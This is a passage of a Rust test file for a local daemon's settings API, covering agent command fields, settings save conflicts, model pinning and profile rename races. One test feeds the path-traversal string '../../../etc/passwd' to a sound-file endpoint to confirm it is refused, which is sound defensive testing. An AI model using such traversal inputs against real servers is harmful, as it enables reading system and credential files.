        assert!(bundled_agent_info(&off, &open, None, || panic!("not probed when off")).is_none());
        // Setup reads the same rule, so an agent that takes the name is the only one counted.
        let mut taken = Config::default();
        taken
            .session
            .custom_agents
            .insert("aoe-agent".into(), "my-agent".into());
        assert!(bundled_agent_info(&taken, &open, None, || true).is_none());
        assert!(!crate::acp::quickstart::bundled_offered(
            &taken,
            &open,
            || true
        ));
    }

    #[test]
    fn acp_command_fields_substitute_data_dir() {
        let dir = std::path::Path::new("/tmp/aoe-data");
        let spec = crate::acp::AgentSpec {
            command: "${aoe_data_dir}/bin/custom-acp".into(),
            args: vec![],
            description: "custom".into(),
            env_allowlist: None,
            plugin_env: None,
        };
        let (cmd, _) = acp_command_fields(Some(&spec), Some(dir));
        let cmd = cmd.expect("spec has a command");
        assert!(
            !cmd.contains("${aoe_data_dir}"),
            "placeholder must be substituted"
        );
        assert!(cmd.starts_with("/tmp/aoe-data/"));

        // The bundled agent resolves through the adapter install, so its
        // command is the bare binary token, not a data-dir path (#3553).
        let registry = crate::acp::AgentRegistry::with_defaults();
        let (cmd, _) = acp_command_fields(registry.get("aoe-agent"), Some(dir));
        assert_eq!(cmd.as_deref(), Some("aoe-agent"));
    }

    #[test]
    fn custom_agent_entries_omit_acp_command_fields() {
        let entries = build_custom_agent_infos(
            &custom_agents(&[("oc-sp", "ocp run sp")]),
            &custom_agents(&[("oc-sp", "ocp run sp acp")]),
            &HashMap::new(),
            &unrestricted(),
        );
        let value = serde_json::to_value(&entries).unwrap();
        assert!(value[0].get("acp_command").is_none());
        assert!(value[0].get("acp_args").is_none());
        // The custom acp command must not leak via the new fields.
        assert!(!value.to_string().contains("ocp run sp"));
    }

    /// Global-only systemd leaves save machine-wide; invalid leaves write nothing.
    #[tokio::test]
    #[serial_test::serial]
    async fn systemd_settings_save_machine_wide_and_reject_invalid_leaves() {
        use serde_json::json;
        let home = tempfile::TempDir::new().unwrap();
        let _home = crate::session::test_support::isolate_home(home.path());
        let state = crate::server::test_support::build_test_app_state(Vec::new());
        let save = |body: serde_json::Value| {
            let state = state.clone();
            async move {
                let response = update_settings(
                    State(state),
                    axum::extract::Query(SettingsQuery {
                        profile: None,
                        layer: None,
                    }),
                    HeaderMap::new(),
                    None,
                    Some(axum::Extension(Principal::LocalPeer { uid: 0 })),
                    Ok(Json(body)),
                )
                .await
                .into_response();
                let status = response.status();
                let body = to_bytes(response.into_body(), usize::MAX).await.unwrap();
                (status, String::from_utf8_lossy(&body).into_owned())
            }
        };
        let (status, _) = save(json!({"systemd": {
            "enabled": false, "slice": "aoe-{profile}.slice", "memory_max": "4G", "tasks_max": 512,
        }}))
        .await;
        assert_eq!(status, StatusCode::OK);
        let saved = crate::session::Config::load().unwrap().systemd;
        assert!(!saved.enabled);
        assert_eq!(saved.slice, "aoe-{profile}.slice");
        assert_eq!(saved.memory_max.as_deref(), Some("4G"));
        assert_eq!(saved.tasks_max, 512);
        assert!(
            saved.survive_daemon_restart,
            "untouched leaves keep their value"
        );
        let profile = crate::session::load_profile_config("test").unwrap();
        assert!(serde_json::to_value(profile)
            .unwrap()
            .get("systemd")
            .is_none());
        for (field, value) in [
            ("slice", json!("aoe.service")),
            ("memory_max", json!("4GB")),
        ] {
            let (status, body) = save(json!({"systemd": {field: value}})).await;
            assert_eq!(status, StatusCode::BAD_REQUEST, "{field}");
            assert!(
                body.contains(&format!("systemd.{field}")),
                "{field}: {body}"
            );
        }
        let after = crate::session::Config::load().unwrap().systemd;
        assert_eq!(after.slice, "aoe-{profile}.slice");
        assert_eq!(after.memory_max.as_deref(), Some("4G"));
    }

    #[tokio::test]
    async fn serve_sound_serves_events_and_refuses_anything_else() {
        let resp = serve_sound(axum::extract::Path("idle".to_string())).await;
        assert_eq!(resp.status(), StatusCode::OK);
        let body = to_bytes(resp.into_body(), 1 << 20).await.unwrap();
        assert_eq!(&body[..], crate::sound::SoundEvent::Idle.wav());

        for name in ["idle.wav", "../../../etc/passwd", "IDLE "] {
            let resp = serve_sound(axum::extract::Path(name.to_string())).await;
            assert_eq!(resp.status(), StatusCode::NOT_FOUND, "{name}");
            let body = to_bytes(resp.into_body(), 1024).await.unwrap();
            assert!(body.is_empty(), "{name}: unexpected body bytes");
        }
    }
    /// A PATCH whose connection dropped can commit after the client's newer edit of the
    /// same leaf; the stamp makes the server drop it instead of restoring the old value.
    #[tokio::test]
    #[serial_test::serial]
    async fn settings_save_drops_a_late_older_write_of_the_same_leaf() {
        use serde_json::json;
        let home = tempfile::TempDir::new().unwrap();
        let _home = crate::session::test_support::isolate_home(home.path());
        let state = crate::server::test_support::build_test_app_state(Vec::new());
        let save = |tab_seq: &'static str, body: serde_json::Value| {
            let state = state.clone();
            async move {
                let mut headers = HeaderMap::new();
                headers.insert(WRITE_STAMP_HEADER, tab_seq.parse().unwrap());
                update_settings(
                    State(state),
                    axum::extract::Query(SettingsQuery {
                        profile: None,
                        layer: Some("machine".into()),
                    }),
                    headers,
                    None,
                    None,
                    Ok(Json(body)),
                )
                .await
                .into_response()
                .status()
            }
        };

        let slice = |slice: &str| json!({"systemd": {"slice": slice}});
        assert_eq!(save("tab1.2", slice("newer.slice")).await, StatusCode::OK);
        assert_eq!(
            save("tab1.1", slice("older.slice")).await,
            StatusCode::CONFLICT
        );
        assert_eq!(
            crate::session::Config::load().unwrap().systemd.slice,
            "newer.slice"
        );
        // Another tab has its own sequence, and an unstamped write is never dropped.
        assert_eq!(
            save("tab2.1", slice("other-tab.slice")).await,
            StatusCode::OK
        );
        assert_eq!(
            update_settings(
                State(state.clone()),
                axum::extract::Query(SettingsQuery {
                    profile: None,
                    layer: Some("machine".into()),
                }),
                HeaderMap::new(),
                None,
                None,
                Ok(Json(json!({"systemd": {"slice": "unstamped.slice"}}))),
            )
            .await
            .into_response()
            .status(),
            StatusCode::OK
        );

        // Consent has its own writer, and still records the stamp it applied.
        let consent = |enabled: bool| json!({"telemetry": {"enabled": enabled}});
        assert_eq!(save("tab3.2", consent(true)).await, StatusCode::OK);
        assert_eq!(save("tab3.1", consent(false)).await, StatusCode::CONFLICT);
        assert!(crate::session::get_telemetry_settings().enabled);
        crate::telemetry::consent::set_consent(false).unwrap();
    }

    #[tokio::test]
    #[serial_test::serial]
    async fn theme_save_drops_a_late_older_write_of_the_same_leaf() {
        use crate::session::config::ColorMode;
        let home = tempfile::TempDir::new().unwrap();
        let _home = crate::session::test_support::isolate_home(home.path());
        let state = crate::server::test_support::build_test_app_state(Vec::new());
        let save = |tab_seq: &'static str, name: Option<String>, mode: Option<ColorMode>| {
            let state = state.clone();
            async move {
                let mut headers = HeaderMap::new();
                headers.insert(WRITE_STAMP_HEADER, tab_seq.parse().unwrap());
                update_theme(
                    State(state),
                    headers,
                    Ok(Json(ThemePatch {
                        name,
                        color_mode: mode,
                    })),
                )
                .await
                .into_response()
                .status()
            }
        };

        assert_eq!(
            save("tab1.2", None, Some(ColorMode::Palette)).await,
            StatusCode::OK
        );
        assert_eq!(
            save("tab1.1", None, Some(ColorMode::Truecolor)).await,
            StatusCode::CONFLICT
        );
        assert_eq!(
            crate::session::Config::load().unwrap().theme.color_mode,
            ColorMode::Palette
        );

        // A fresh name still lands when its stale color mode is dropped from the same patch.
        let name = crate::tui::styles::available_themes().remove(0);
        assert_eq!(
            save("tab1.1", Some(name.clone()), Some(ColorMode::Truecolor)).await,
            StatusCode::OK
        );
        let theme = crate::session::Config::load().unwrap().theme;
        assert_eq!(theme.name, name);
        assert_eq!(theme.color_mode, ColorMode::Palette);
    }

    async fn put_default_model(
        state: &Arc<AppState>,
        profile: &str,
        agent: &str,
        model: &str,
    ) -> (StatusCode, Option<String>, serde_json::Value) {
        let resp = set_agent_default_model(
            State(state.clone()),
            axum::extract::Path((profile.to_string(), agent.to_string())),
            Ok(Json(AgentDefaultModelBody {
                model: model.to_string(),
            })),
        )
        .await;
        let status = resp.status();
        let code = resp
            .headers()
            .get(crate::daemon::ERROR_CODE_HEADER)
            .map(|v| v.to_str().unwrap().to_string());
        let body = to_bytes(resp.into_body(), usize::MAX).await.unwrap();
        (status, code, serde_json::from_slice(&body).unwrap())
    }

    async fn get_default_model(profile: &str, agent: &str) -> serde_json::Value {
        let resp = get_agent_default_model(axum::extract::Path((
            profile.to_string(),
            agent.to_string(),
        )))
        .await;
        assert_eq!(resp.status(), StatusCode::OK);
        let body = to_bytes(resp.into_body(), usize::MAX).await.unwrap();
        serde_json::from_slice(&body).unwrap()
    }

    fn set_profile_acp_defaults(profile: &str, defaults: serde_json::Value) {
        crate::session::update_profile_config(profile, |p| {
            p.overrides.remove("acp");
            if defaults.as_object().is_some_and(|d| !d.is_empty()) {
                p.overrides.insert(
                    "acp".to_string(),
                    serde_json::json!({ "acp_defaults": defaults }),
                );
            }
            Ok(())
        })
        .unwrap();
    }

    fn set_machine_acp_defaults(defaults: serde_json::Value) {
        crate::session::update_config(|c| {
            c.acp.acp_defaults = serde_json::from_value(defaults).unwrap();
        })
        .unwrap();
    }

    fn profile_acp(profile: &str) -> serde_json::Value {
        let config = crate::session::load_profile_config(profile).unwrap();
        config.overrides.get("acp").cloned().unwrap_or_default()
    }

    /// The PUT changes only the Agent's `model`, in the key its reads resolve to, and copies
    /// nothing down from the machine layer.
    #[tokio::test]
    #[serial_test::serial]
    async fn agent_default_model_put_writes_only_that_model() {
        use serde_json::json;
        let _home = crate::session::test_support::isolate_app_dir();
        crate::session::create_profile("work").unwrap();
        let state = crate::server::test_support::build_test_app_state(Vec::new());
        set_machine_acp_defaults(json!({"claude": {"effort": "high"}}));
        let kept = json!({"mode": "plan", "effort": "low", "effort_by_model": {"x": "max"}});
        for (name, before, agent, key, after) in [
            (
                "no entry",
                json!({}),
                "claude",
                "claude",
                json!({"claude": {"model": "m"}}),
            ),
            (
                "entry with other fields",
                json!({"claude": kept}),
                "claude",
                "claude",
                json!({"claude": {"mode": "plan", "effort": "low", "effort_by_model": {"x": "max"}, "model": "m"}}),
            ),
            (
                "another Agent's entry",
                json!({"opencode": {"model": "o", "pin_model": true}}),
                "claude",
                "claude",
                json!({"opencode": {"model": "o", "pin_model": true}, "claude": {"model": "m"}}),
            ),
            (
                "legacy alias with only claude set",
                json!({"claude": {"model": "old"}}),
                "claude-code",
                "claude",
                json!({"claude": {"model": "m"}}),
            ),
            (
                "legacy alias with its own entry",
                json!({"claude": {"model": "c"}, "claude-code": {"model": "own"}}),
                "claude-code",
                "claude-code",
                json!({"claude": {"model": "c"}, "claude-code": {"model": "m"}}),
            ),
        ] {
            set_profile_acp_defaults("work", before);
            let (status, _, body) = put_default_model(&state, "work", agent, " m ").await;
            assert_eq!(status, StatusCode::OK, "{name}: {body}");
            assert_eq!(
                body,
                json!({"profile": "work", "agent_key": key, "model": "m", "pinned": false}),
                "{name}"
            );
            assert_eq!(
                profile_acp("work"),
                json!({"acp_defaults": after}),
                "{name}"
            );
            assert_eq!(get_default_model("work", agent).await, body, "{name}");
        }
        set_profile_acp_defaults("work", json!({}));
        put_default_model(&state, "work", "claude", "m").await;
        let resolved = crate::session::resolve_config("work").unwrap();
        assert_eq!(
            resolved
                .acp
                .acp_defaults_for("claude")
                .unwrap()
                .effort
                .as_deref(),
            Some("high"),
            "a machine-level effort stays inherited"
        );
    }

    /// A pin the profile resolves, from either layer, refuses the write and leaves the profile
    /// file untouched, including a pin saved after the caller last read the default and a
    /// pin with no model yet, which the write would make a pin.
    #[tokio::test]
    #[serial_test::serial]
    async fn agent_default_model_put_refuses_a_pin_in_either_layer() {
        use serde_json::json;
        let _home = crate::session::test_support::isolate_app_dir();
        crate::session::create_profile("work").unwrap();
        let state = crate::server::test_support::build_test_app_state(Vec::new());
        let pin = |model: &str| json!({"claude": {"model": model, "pin_model": true}});
        for (name, profile, machine, requested) in [
            ("pinned in the profile", pin("p"), json!({}), "m"),
            ("pinned on the machine", json!({}), pin("p"), "m"),
            ("pinned to the requested model", pin("m"), json!({}), "m"),
            (
                "a pin with no model in the profile",
                json!({"claude": {"pin_model": true}}),
                json!({}),
                "m",
            ),
            (
                "a pin with no model on the machine",
                json!({}),
                json!({"claude": {"pin_model": true}}),
                "m",
            ),
        ] {
            set_machine_acp_defaults(json!({}));
            set_profile_acp_defaults("work", json!({}));
            assert_eq!(
                get_default_model("work", "claude").await["pinned"],
                false,
                "{name}"
            );
            set_machine_acp_defaults(machine);
            set_profile_acp_defaults("work", profile);
            assert_eq!(
                get_default_model("work", "claude").await["pinned"],
                true,
                "{name}"
            );
            let path =
                crate::session::config::profile_config::get_profile_config_path("work").unwrap();
            let file = std::fs::read(&path).unwrap_or_default();
            let (status, code, body) = put_default_model(&state, "work", "claude", requested).await;
            assert_eq!(status, StatusCode::CONFLICT, "{name}: {body}");
            assert_eq!(code.as_deref(), Some("model_pinned"), "{name}");
            assert_eq!(body["error"], "model_pinned", "{name}");
            assert_eq!(std::fs::read(&path).unwrap_or_default(), file, "{name}");
        }
        // The profile's `pin_model` overrides the machine's, as a spawn resolves it.
        set_machine_acp_defaults(pin("p"));
        set_profile_acp_defaults("work", json!({"claude": {"pin_model": false}}));
        assert_eq!(get_default_model("work", "claude").await["pinned"], false);
        let (status, _, body) = put_default_model(&state, "work", "claude", "m").await;
        assert_eq!(
            status,
            StatusCode::OK,
            "machine pins, profile unpins: {body}"
        );
    }

    /// A rename or delete reaching the profile between the PUT's check and its write waits for
    /// the write, even when the request is cancelled, so nothing recreates the old name and a
    /// rename carries the new default.
    #[tokio::test(flavor = "multi_thread", worker_threads = 2)]
    #[serial_test::serial]
    async fn agent_default_model_put_holds_the_profile_against_a_rename_or_delete(
    ) -> anyhow::Result<()> {
        use crate::daemon::ProfileMutation;
        let mutation = |rename: bool| {
            if rename {
                ProfileMutation::Rename {
                    name: "work".into(),
                    body: crate::daemon::RenameProfileBody {
                        new_name: "renamed".into(),
                    },
                }
            } else {
                ProfileMutation::Delete {
                    name: "work".into(),
                    query: Default::default(),
                }
            }
        };
        for (rename, cancelled) in [(true, false), (false, false), (true, true), (false, true)] {
            let name = format!(
                "{}{}",
                if rename { "rename" } else { "delete" },
                if cancelled { ", cancelled" } else { "" }
            );
            // A fresh app dir per row, so no row sees another's profiles.
            let _home = crate::session::test_support::isolate_app_dir();
            let root = crate::session::get_app_dir()?;
            crate::session::purge_owners::initialize(&root)?;
            let state = crate::server::test_support::build_test_app_state(Vec::new());
            let carried_to = rename.then_some("renamed");
            // A delete must leave a profile behind.
            crate::session::create_profile("other")?;
            crate::session::create_profile("work")?;
            assert!(
                root.join("profiles/work").exists() && !root.join("profiles/renamed").exists(),
                "{name}: the row's fixture"
            );
            crate::server::test_support::refresh_canonical_metadata_for_test(&state).await;
            let (entered, checked) = tokio::sync::oneshot::channel();
            let (resume, paused) = std::sync::mpsc::channel();
            *AGENT_DEFAULT_MODEL_CHECKED.lock().unwrap() = Some(ProfileCommitPause {
                profile: "work".into(),
                entered,
                resume: paused,
            });
            let mut put = tokio::spawn({
                let state = state.clone();
                async move { put_default_model(&state, "work", "claude", "m").await }
            });
            reach_checkpoint(&AGENT_DEFAULT_MODEL_CHECKED, checked, &mut put, &name).await;
            let put = if cancelled {
                put.abort();
                assert!(put.await.unwrap_err().is_cancelled(), "{name}");
                None
            } else {
                Some(put)
            };
            assert!(
                state.profile_namespace.try_write().is_err(),
                "{name}: the PUT must hold the namespace between its check and its write"
            );
            let commit = tokio::spawn(commit_profile(state.clone(), mutation(rename)));
            // With the namespace held, a failed read means the mutation is queued for it.
            let deadline = tokio::time::Instant::now() + std::time::Duration::from_secs(10);
            while state.profile_namespace.try_read().is_ok() {
                assert!(
                    tokio::time::Instant::now() < deadline,
                    "{name} never queued"
                );
                tokio::task::yield_now().await;
            }
            assert!(!commit.is_finished(), "{name}");
            resume.send(())?;
            if let Some(put) = put {
                let (status, _, body) = put.await?;
                assert_eq!(status, StatusCode::OK, "{name}: {body}");
            }
            // The mutation gets the namespace only once the write releases it.
            assert_eq!(commit.await?.status(), StatusCode::OK, "{name}");
            assert!(
                !root.join("profiles/work").exists(),
                "{name}: the PUT recreated the profile"
            );
            if let Some(carried_to) = carried_to {
                assert_eq!(
                    profile_acp(carried_to)["acp_defaults"]["claude"]["model"],
                    "m",
                    "{name}"
                );
            }
        }
        Ok(())
    }

    /// A machine-wide save cancelled after its write lands still tells the plugin it changed: a
    /// retry of its stamp is stale, so nothing else would.
    #[tokio::test(flavor = "multi_thread", worker_threads = 2)]
    #[serial_test::serial]
    async fn a_cancelled_plugin_settings_save_still_notifies_the_plugin() -> anyhow::Result<()> {
        use serde_json::json;
        let _reload = crate::plugin::ReloadRegistryOnDrop;
        let _home = crate::session::test_support::isolate_app_dir();
        let source = tempfile::tempdir()?;
        std::fs::write(
            source.path().join("aoe-plugin.toml"),
            "id = \"acme.notify\"\nname = \"Notify\"\nversion = \"1.0.0\"\napi_version = 14\n[[settings]]\nkey = \"text\"\nlabel = \"Text\"\ntype = \"string\"\ndefault = \"old\"\n",
        )?;
        crate::plugin::install::install(source.path().to_str().unwrap(), true, false).await?;
        let state =
            crate::server::test_support::build_test_app_state_configured(Vec::new(), |state| {
                state.plugin_host = Some(
                    crate::plugin::host::PluginHost::new(
                        &crate::session::get_app_dir().unwrap(),
                        "default",
                        None,
                        state.runtime.work.clone(),
                    )
                    .unwrap(),
                );
            });
        let host = state.plugin_host.clone().unwrap();
        let save = |state: Arc<AppState>| async move {
            let mut headers = HeaderMap::new();
            headers.insert(WRITE_STAMP_HEADER, "notify-tab.1".parse().unwrap());
            update_settings(
                State(state),
                axum::extract::Query(SettingsQuery {
                    profile: None,
                    layer: Some("machine".into()),
                }),
                headers,
                None,
                Some(axum::Extension(Principal::LocalPeer { uid: 0 })),
                Ok(Json(json!({"plugin:acme.notify": {"text": "new"}}))),
            )
            .await
            .into_response()
        };
        let (entered, written) = tokio::sync::oneshot::channel();
        let (resume, paused) = std::sync::mpsc::channel();
        *MACHINE_SETTINGS_WRITTEN.lock().unwrap() = Some(ProfileCommitPause {
            profile: "notify-tab".into(),
            entered,
            resume: paused,
        });
        let mut patch = tokio::spawn(save(state.clone()));
        reach_checkpoint(&MACHINE_SETTINGS_WRITTEN, written, &mut patch, "the save").await;
        let before = host.settings_revision_for_test();
        patch.abort();
        assert!(patch.await.unwrap_err().is_cancelled());
        resume.send(())?;
        let deadline = tokio::time::Instant::now() + std::time::Duration::from_secs(10);
        while host.settings_revision_for_test() == before {
            assert!(
                tokio::time::Instant::now() < deadline,
                "a cancelled save's write didn't notify its plugin"
            );
            tokio::time::sleep(std::time::Duration::from_millis(10)).await;
        }
        assert_eq!(
            save(state.clone()).await.status(),
            StatusCode::CONFLICT,
            "a retry of the landed stamp must be stale"
        );
        let settings =
            serde_json::to_value(&crate::session::Config::load()?.plugins["acme.notify"].settings)?;
        assert_eq!(settings["text"], json!("new"));
        Ok(())
    }

    /// What an op paused at a checkpoint answered, for the failure when it answers first.
    trait CheckpointAnswer {
        async fn describe(self) -> String;
    }

    impl CheckpointAnswer for axum::response::Response {
        async fn describe(self) -> String {
            let status = self.status();
            let body = axum::body::to_bytes(self.into_body(), usize::MAX)
                .await
                .unwrap_or_default();
            format!("{status}: {}", String::from_utf8_lossy(&body))
        }
    }

    impl CheckpointAnswer for (StatusCode, Option<String>, serde_json::Value) {
        async fn describe(self) -> String {
            let (status, code, body) = self;
            format!("{status} ({code:?}): {body}")
        }
    }

    /// Waits for `op` to signal `entered` from `slot`'s pause. If `op` answers first, or never
    /// gets there, it clears the slot and fails with what `op` answered instead of hanging.
    async fn reach_checkpoint<T: CheckpointAnswer>(
        slot: &std::sync::Mutex<Option<ProfileCommitPause>>,
        entered: tokio::sync::oneshot::Receiver<()>,
        op: &mut tokio::task::JoinHandle<T>,
        what: &str,
    ) {
        let answered = tokio::select! {
            reached = entered => {
                if reached.is_ok() {
                    return;
                }
                None
            }
            answer = &mut *op => Some(answer),
            () = tokio::time::sleep(std::time::Duration::from_secs(10)) => None,
        };
        slot.lock().unwrap().take();
        match answered {
            Some(Ok(answer)) => {
                panic!(
                    "{what} answered before its checkpoint: {}",
                    answer.describe().await
                );
            }
            Some(Err(e)) => panic!("{what} ended before its checkpoint: {e}"),
            None => panic!("{what} never reached its checkpoint"),
        }
    }

    /// A rename or delete reaching the profile between a settings save's check and its write
    /// waits for the write, even when the request is cancelled, so nothing recreates the old
    /// name. A cancelled save still records its stamp, so an older write of the leaf is stale.
    #[tokio::test(flavor = "multi_thread", worker_threads = 2)]
    #[serial_test::serial]
    async fn settings_saves_hold_the_namespace_from_their_check_to_their_write(
    ) -> anyhow::Result<()> {
        use crate::daemon::ProfileMutation;
        use serde_json::json;
        let mutation = |rename: bool| {
            if rename {
                ProfileMutation::Rename {
                    name: "work".into(),
                    body: crate::daemon::RenameProfileBody {
                        new_name: "renamed".into(),
                    },
                }
            } else {
                ProfileMutation::Delete {
                    name: "work".into(),
                    query: Default::default(),
                }
            }
        };
        // `PATCH /api/profiles/work/settings`, or `PATCH /api/settings` at work's profile layer.
        let save = |state: Arc<AppState>, via_settings: bool, stamp: String| async move {
            let mut headers = HeaderMap::new();
            headers.insert(WRITE_STAMP_HEADER, stamp.parse().unwrap());
            let body = Ok(Json(json!({"session": {"default_tool": "codex"}})));
            let loopback = Some(axum::Extension(Principal::LocalPeer { uid: 0 }));
            if via_settings {
                let query = SettingsQuery {
                    profile: Some("work".into()),
                    layer: Some("profile".into()),
                };
                update_settings(
                    State(state),
                    axum::extract::Query(query),
                    headers,
                    None,
                    loopback,
                    body,
                )
                .await
                .into_response()
            } else {
                update_profile_settings(
                    State(state),
                    axum::extract::Path("work".into()),
                    headers,
                    None,
                    loopback,
                    body,
                )
                .await
                .into_response()
            }
        };
        for (row, (name, via_settings, rename, cancelled)) in [
            ("profile settings, rename", false, true, false),
            ("profile settings, delete", false, false, false),
            ("profile settings, rename, cancelled", false, true, true),
            ("profile settings, delete, cancelled", false, false, true),
            ("settings, rename, cancelled", true, true, true),
        ]
        .into_iter()
        .enumerate()
        {
            // A fresh app dir per row, so no row sees another's profiles. The stamp table is
            // process-wide, so each row stamps from its own tab.
            let _home = crate::session::test_support::isolate_app_dir();
            let root = crate::session::get_app_dir()?;
            crate::session::purge_owners::initialize(&root)?;
            let state = crate::server::test_support::build_test_app_state(Vec::new());
            let tab = format!("namespace-race-{row}");
            // A delete must leave a profile behind.
            crate::session::create_profile("other")?;
            crate::session::create_profile("work")?;
            crate::server::test_support::refresh_canonical_metadata_for_test(&state).await;
            let (entered, checked) = tokio::sync::oneshot::channel();
            let (resume, paused) = std::sync::mpsc::channel();
            *PROFILE_PATCH_CHECKED.lock().unwrap() = Some(ProfileCommitPause {
                profile: "work".into(),
                entered,
                resume: paused,
            });
            let mut patch = tokio::spawn(save(state.clone(), via_settings, format!("{tab}.5")));
            reach_checkpoint(&PROFILE_PATCH_CHECKED, checked, &mut patch, name).await;
            assert!(
                state.profile_namespace.try_write().is_err(),
                "{name}: the save must hold the namespace between its check and its write"
            );
            let patch = if cancelled {
                patch.abort();
                assert!(patch.await.unwrap_err().is_cancelled(), "{name}");
                assert!(
                    state.profile_namespace.try_write().is_err(),
                    "{name}: the cancelled save's write must keep the namespace"
                );
                None
            } else {
                Some(patch)
            };
            let commit = tokio::spawn(commit_profile(state.clone(), mutation(rename)));
            // With the namespace held, a failed read means the mutation is queued for it.
            let deadline = tokio::time::Instant::now() + std::time::Duration::from_secs(10);
            while state.profile_namespace.try_read().is_ok() {
                assert!(
                    tokio::time::Instant::now() < deadline,
                    "{name} never queued"
                );
                tokio::task::yield_now().await;
            }
            assert!(!commit.is_finished(), "{name}");
            resume.send(())?;
            if let Some(patch) = patch {
                assert_eq!(patch.await?.status(), StatusCode::OK, "{name}");
            }
            // The mutation gets the namespace only once the write releases it.
            assert_eq!(commit.await?.status(), StatusCode::OK, "{name}");
            assert!(
                !root.join("profiles/work").exists(),
                "{name}: the save recreated the profile"
            );
            if rename {
                let config = crate::session::load_profile_config("renamed")?;
                assert_eq!(
                    config.overrides["session"]["default_tool"], "codex",
                    "{name}: the rename dropped the saved leaf"
                );
            }
            // Recorded by the write itself: an older stamp of the leaf is stale, where an
            // unrecorded one would reach the missing profile and fail.
            let older = save(state.clone(), via_settings, format!("{tab}.4")).await;
            assert_eq!(
                older.status(),
                StatusCode::CONFLICT,
                "{name}: the save's stamp wasn't recorded"
            );
        }
        Ok(())
    }

    /// A profile-layer settings save keeps the namespace through its read-back, so a rename
    /// waits for the answer and the answer is the profile it saved, not machine-wide values.
    #[tokio::test(flavor = "multi_thread", worker_threads = 2)]
    #[serial_test::serial]
    async fn a_profile_settings_save_answers_from_the_profile_it_saved() -> anyhow::Result<()> {
        use serde_json::json;
        let _home = crate::session::test_support::isolate_app_dir();
        let root = crate::session::get_app_dir()?;
        crate::session::purge_owners::initialize(&root)?;
        let state = crate::server::test_support::build_test_app_state(Vec::new());
        crate::session::create_profile("work")?;
        crate::server::test_support::refresh_canonical_metadata_for_test(&state).await;
        let (entered, read_back) = tokio::sync::oneshot::channel();
        let (resume, paused) = std::sync::mpsc::channel();
        *SETTINGS_READ_BACK.lock().unwrap() = Some(ProfileCommitPause {
            profile: "work".into(),
            entered,
            resume: paused,
        });
        let mut patch = tokio::spawn({
            let state = state.clone();
            async move {
                let query = SettingsQuery {
                    profile: Some("work".into()),
                    layer: Some("profile".into()),
                };
                let body = Ok(Json(json!({"session": {"default_tool": "codex"}})));
                let loopback = Some(axum::Extension(Principal::LocalPeer { uid: 0 }));
                update_settings(
                    State(state),
                    axum::extract::Query(query),
                    HeaderMap::new(),
                    None,
                    loopback,
                    body,
                )
                .await
                .into_response()
            }
        });
        reach_checkpoint(&SETTINGS_READ_BACK, read_back, &mut patch, "the save").await;
        assert!(
            state.profile_namespace.try_write().is_err(),
            "the save released the namespace before its read-back"
        );
        let rename = crate::daemon::ProfileMutation::Rename {
            name: "work".into(),
            body: crate::daemon::RenameProfileBody {
                new_name: "renamed".into(),
            },
        };
        let commit = tokio::spawn(commit_profile(state.clone(), rename));
        // With the namespace held, a failed read means the rename is queued for it.
        let deadline = tokio::time::Instant::now() + std::time::Duration::from_secs(10);
        while state.profile_namespace.try_read().is_ok() {
            assert!(
                tokio::time::Instant::now() < deadline,
                "the rename never queued"
            );
            tokio::task::yield_now().await;
        }
        assert!(
            !commit.is_finished(),
            "the rename didn't wait for the answer"
        );
        resume.send(())?;
        let answer = patch.await?;
        assert_eq!(answer.status(), StatusCode::OK);
        let body = axum::body::to_bytes(answer.into_body(), usize::MAX).await?;
        let config: serde_json::Value = serde_json::from_slice(&body)?;
        assert_eq!(
            config["session"]["default_tool"], "codex",
            "the save answered with another layer's values"
        );
        assert_eq!(commit.await?.status(), StatusCode::OK);
        assert_eq!(
            crate::session::load_profile_config("renamed")?.overrides["session"]["default_tool"],
            "codex"
        );
        Ok(())
    }

    /// An unqualified settings save that arrives while a rename of the served profile holds the
    /// namespace waits before reading the served name, so it saves to the renamed profile.
    #[tokio::test(flavor = "multi_thread", worker_threads = 2)]
    #[serial_test::serial]
    async fn an_unqualified_save_during_a_rename_saves_to_the_renamed_profile() -> anyhow::Result<()>
    {
        use serde_json::json;
        let _home = crate::session::test_support::isolate_app_dir();
        let root = crate::session::get_app_dir()?;
        crate::session::purge_owners::initialize(&root)?;
        let state = crate::server::test_support::build_test_app_state(Vec::new());
        crate::session::create_profile("work")?;
        let served = state.served_profile().to_string();
        state.rename_served_profile(&served, "work");
        crate::server::test_support::refresh_canonical_metadata_for_test(&state).await;
        let (entered, committed) = tokio::sync::oneshot::channel();
        let (resume, paused) = std::sync::mpsc::channel();
        *PROFILE_COMMIT_PAUSE.lock().unwrap() = Some(ProfileCommitPause {
            profile: "work".into(),
            entered,
            resume: paused,
        });
        let mut rename = tokio::spawn(commit_profile(
            state.clone(),
            crate::daemon::ProfileMutation::Rename {
                name: "work".into(),
                body: crate::daemon::RenameProfileBody {
                    new_name: "renamed".into(),
                },
            },
        ));
        // Paused under the namespace, with the directory moved and the served name not yet.
        reach_checkpoint(&PROFILE_COMMIT_PAUSE, committed, &mut rename, "the rename").await;
        assert_eq!(&*state.served_profile(), "work");
        let save = update_settings(
            State(state.clone()),
            axum::extract::Query(SettingsQuery {
                profile: None,
                layer: None,
            }),
            HeaderMap::new(),
            None,
            Some(axum::Extension(Principal::LocalPeer { uid: 0 })),
            Ok(Json(json!({"session": {"default_tool": "codex"}}))),
        );
        tokio::pin!(save);
        assert!(futures_util::poll!(&mut save).is_pending());
        resume.send(())?;
        assert_eq!(rename.await?.status(), StatusCode::OK);
        assert_eq!(
            save.await.status(),
            StatusCode::OK,
            "the save addressed the profile's old name"
        );
        assert_eq!(
            crate::session::load_profile_config("renamed")?.overrides["session"]["default_tool"],
            "codex"
        );
        Ok(())
    }

    /// The PUT answers from the machine config its pin check read, so a machine pin saved
    /// during the write can't make a successful save report the pin.
    #[tokio::test(flavor = "multi_thread", worker_threads = 2)]
    #[serial_test::serial]
    async fn agent_default_model_put_answers_from_the_machine_config_it_checked(
    ) -> anyhow::Result<()> {
        use serde_json::json;
        let _home = crate::session::test_support::isolate_app_dir();
        crate::session::create_profile("work")?;
        set_machine_acp_defaults(json!({}));
        let state = crate::server::test_support::build_test_app_state(Vec::new());
        let (entered, read) = tokio::sync::oneshot::channel();
        let (resume, paused) = std::sync::mpsc::channel();
        *AGENT_DEFAULT_MODEL_READ.lock().unwrap() = Some(ProfileCommitPause {
            profile: "work".into(),
            entered,
            resume: paused,
        });
        let mut put = tokio::spawn({
            let state = state.clone();
            async move { put_default_model(&state, "work", "claude", "m").await }
        });
        reach_checkpoint(&AGENT_DEFAULT_MODEL_READ, read, &mut put, "the PUT").await;
